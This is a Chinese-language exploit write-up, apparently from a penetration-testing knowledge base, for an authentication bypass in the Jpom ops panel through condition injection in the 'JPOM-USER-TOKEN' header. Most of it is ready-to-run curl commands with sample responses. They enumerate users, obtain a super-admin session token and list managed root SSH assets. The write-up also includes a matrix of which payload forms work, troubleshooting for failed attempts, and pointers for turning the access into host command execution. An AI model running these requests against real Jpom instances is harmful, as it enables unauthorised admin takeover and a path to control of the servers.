# Jpom JPOM-USER-TOKEN 头条件注入 → 鉴权短路 → 超管控制面

## 0. 结论

Jpom 2.10.0–2.11.12 的登录拦截器（`LoginInterceptor`）把请求头 `JPOM-USER-TOKEN`
的值当作 Hutool Condition 表达式拼接求值。投递 **`JPOM-USER-TOKEN: is not null`**
（字段名 + 运算符的完整三元组形态）后条件恒真，鉴权被短路：

- 零 Cookie、零账号、零口令 → 直接读到真实用户列表；
- `/user/user-basic-info` 返回 `superSystemUser=true` 并吐出超管 `md5Token` → **超管身份**；
- 超管身份下可读脚本库命令体、工作空间、以及面板托管的 SSH 资产（含 root 登录方式）→
  **等价于主机控制面**（Jpom 本身就跑在线构建/脚本执行/SSH 终端）。

> 与「Jpom 面板对公网暴露 + 版本命中」的 recon 条目是两层证据：
> 那条只主张暴露面与版本，本条是**实测拿到超管回显**的利用条目。

## 1. 前置条件

- Jpom 版本在 `2.10.0 – 2.11.12`（本例 2.11.12，区间上界）。
- 管理端口可从攻击面直达（本例 `http://<host>:3809`，HTTP 直连，前置 nginx）。
- 零凭据；串行发送，间隔 ≥1s。
- 若经由代理/中间设备，先确认响应体未被改写（可疑时 `curl --noproxy '*'` 直连复测）。

## 2. 判定三步（顺序不能省）

### ① 零凭据基线（必做，否则无法归因到请求头）

```bash
H='http://<host>:3809'
curl -sS -m 10 -X POST -H 'Content-Type: application/json' -d '{}' \
  "$H/user/get_user_list"
# → 200 / 55B
# {"code":800,"msg":"登录信息已失效,重新登录"}
```

同一实例的三种响应要能区分，否则会把「路由不存在」误判成「被鉴权拦住」：

| 响应 | 字节 | 含义 |
|---|---|---|
| `{"code":800,"msg":"登录信息已失效,重新登录"}` | 55B | 鉴权拦截（正常业务响应） |
| `{"msg":"没有找到对应的资源","code":500}` | 68~77B | **路由不存在**（API 前缀猜错） |
| `{"code":405,"msg":"不被支持的请求方式"}` | 92~93B | 方法不对 |

### ② 命中：仅追加一个请求头，其余完全相同

```bash
curl -sS -m 10 -X POST -H 'Content-Type: application/json' \
  -H 'JPOM-USER-TOKEN: is not null' -d '{}' \
  "$H/user/get_user_list"
# → 200 / 802B
# {"code":200,"msg":"","data":{"result":[
#    {"id":"<user1>","name":"开发","parent":"<adminId>","systemUser":0,"status":1},
#    {"id":"<adminId>","name":"系统管理员","systemUser":1,"superSystemUser":true,"status":1}],
#  "total":2}}
```

### ③ 确认拿到超管（不是普通用户）

```bash
curl -sS -X POST -H 'Content-Type: application/json' \
  -H 'JPOM-USER-TOKEN: is not null' -d '{}' \
  "$H/user/user-basic-info"
# → 200 / 216B
# {"code":200,"msg":"","data":{"demoUser":false,"superSystemUser":true,"systemUser":true,
#   "name":"系统管理员","id":"<adminId>","bindMfa":true,"forceMfa":false,
#   "md5Token":"<REDACTED>"}}
```

`superSystemUser=true` + 非空 `md5Token` = 超管级会话标识，全部管理接口随即可读。

## 3. payload 形态矩阵（决定成败的关键，务必按此校形）

同一端点，串行间隔 ≥1s：

| `JPOM-USER-TOKEN` 取值 | 结果 |
|---|---|
| `is not null` | **命中** 200 / 802B |
| `IS NOT NULL` | **命中**（大小写不敏感） |
| `${is not null}` | 失效 200 / 55B |
| `+is+not+null` | 失效 |
| `is+not+null` | 失效 |
| `1 is not null` | 失效 |
| `token is not null` | 失效 |
| `' is not null` | 502 / 0B（被前置 nginx 拒绝，未到应用） |

结论：**必须是「字段名 + is not null」完整三元组**；纯操作符、模板语法 `${}`、URL 编码形态全部无效。
这与 Hutool Condition 把整段当表达式求值（左侧字段须可解析）的机理一致——也解释了为什么
`token is not null`（不存在的字段）不成立，而 `is not null`（拦截器内部字段名）成立。

## 4. 超管身份下能读什么（全部只读，零副作用）

```bash
K='JPOM-USER-TOKEN: is not null'
J='Content-Type: application/json'

# 4.1 脚本库（在线构建/脚本执行的命令体）
curl -sS -X POST -H "$K" -H "$J" -d '{}' "$H/script/list"
# → 200，返回 name + context 命令体，如 "npm install && npm run build:prod"、"mvn clean package"
curl -sS -H "$K" "$H/script/get?id=<scriptId>"     # 单脚本详情

# 4.2 工作空间（决定后续脚本/构建能落在哪个域）
curl -sS -H "$K" "$H/user/workspace_list"
# → 200，DEFAULT / DEFAULT-EXECUTE / -UPLOAD / -DOWNLOAD / -DEL / -EDIT / -REMOTE_DOWNLOAD

# 4.3 托管 SSH 资产（主机命令通道清单，最有价值的一步）
curl -sS -X POST -H "$K" -H "$J" \
  -d '{"workspaceId":"DEFAULT","page":1,"pageSize":20}' \
  "$H/system/assets/ssh/list-data"
# → 200 / ~896B
# {"code":200,"data":{"result":[{"name":"<asset>","host":"127.0.0.1","port":<port>,
#   "user":"root","connectType":"PUBKEY","status":1,"statusMsg":"执行成功",
#   "hostName":"<host>","osName":"CentOS Stream release 9"}]}}
```

`status=1 / statusMsg=执行成功` 表示面板已用该凭据成功连通过 —— 这是现成的主机命令通道，
后续可结合 Jpom 自带的脚本执行 / SSH 终端功能落地命令。

## 5. 未打通的一环（如实记录，别重复踩）

WebSocket 脚本执行端点不认 HTTP 头注入：

```
ws://<host>:3809/socket/script_run?userId=<u>&id=<scriptId>&type=script&nodeId=system&workspaceId=DEFAULT
```

带 `JPOM-USER-TOKEN: is not null` 与不带该头，表现相同：连接建立后**首帧返回「用户不存在」并立即断开**。

判读：该 WS 通道的身份来自 query 的 `userId`（需对应真实用户及其 long-term token），
HTTP 头的注入不作用于 WS 握手的用户解析。因此「靠此头直接触发脚本执行拿命令回显」这条路**不通**，
需要另找 `userId` 对应的真实 token（例如从 `md5Token` 派生/复用会话）或走 SSH 资产那条链路。
主机控制证据应停在「超管身份 + 可读全部托管凭据与脚本 + 已登录 SSH 资产」，不要把它写成已取得 shell。

## 6. 副作用雷区（实操必须避开）

探测中误将 `POST /user/save_basicInfo.json` 以空 body 发出，返回
`{"code":200,"msg":"修改成功"}`；对比 `/user/get_user_list` 里该管理员的
`modifyTimeMillis`，确认资料行被更新了一次（提交字段为空/默认，未改口令、未新增用户）。

**结论：空 body 也会落写。** 拿到超管后只打 `list` / `get` / `info` 这类只读路由，
绝不要用 POST 去碰 `save*` / `update*` / `delete*` / `restart` / `build` 类接口。

## 7. 证伪条件（结论成立与否的硬边界）

1. 去掉 `JPOM-USER-TOKEN: is not null` 后 `/user/get_user_list` 仍返回用户列表 → 本结论不成立
   （实测无头为 55B / code 800）。
2. 换成任意无关值（如 `token is not null`）也能返回数据 → 机理不是 Hutool Condition 解析
   （实测只有三元组形态命中）。
3. `/user/user-basic-info` 的 `superSystemUser=false` 或 `md5Token` 为空 → 未取得超管身份。

## 8. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 加头后仍是 55B / code 800 | 头值被改写：确认是「字段名 + is not null」，不要加 `${}`、不要 URL 编码、不要多余前缀；`curl -v` 看实际发出的头 |
| 返回 502 / 0 字节 | 前置 nginx 把带引号或特殊字符的头拦了（本例 `' is not null` 即 502），去掉引号 |
| 返回 68~77B「没有找到对应的资源」 | 路由前缀错，去首页 `<script src>` 的 index bundle 里 grep 真实路径族 |
| 返回 405 | HTTP 方法错，`/user/*` 多为 POST |
| 加头后 200 但 `superSystemUser` 为 false | 命中但落到普通账号上下文，换 `/user/user-basic-info` 复核；仍为 false 则不是超管，结论降级 |
| 换出口 IP 后全部超时/拒绝 | 存在来源 IP 白名单，判定降级为「对特定网段可达」 |
| WS `/socket/script_run` 回「用户不存在」 | 该通道身份取自 query `userId`，HTTP 头注入无效（见第 5 节） |

## 9. 检索词

Jpom、2.11.12、JPOM-USER-TOKEN、Hutool、Condition、条件注入、表达式注入、认证绕过、LoginInterceptor、
superSystemUser、md5Token、超管、3809、运维面板、脚本库、SSH 资产、CVE-2026-120201、主机控制面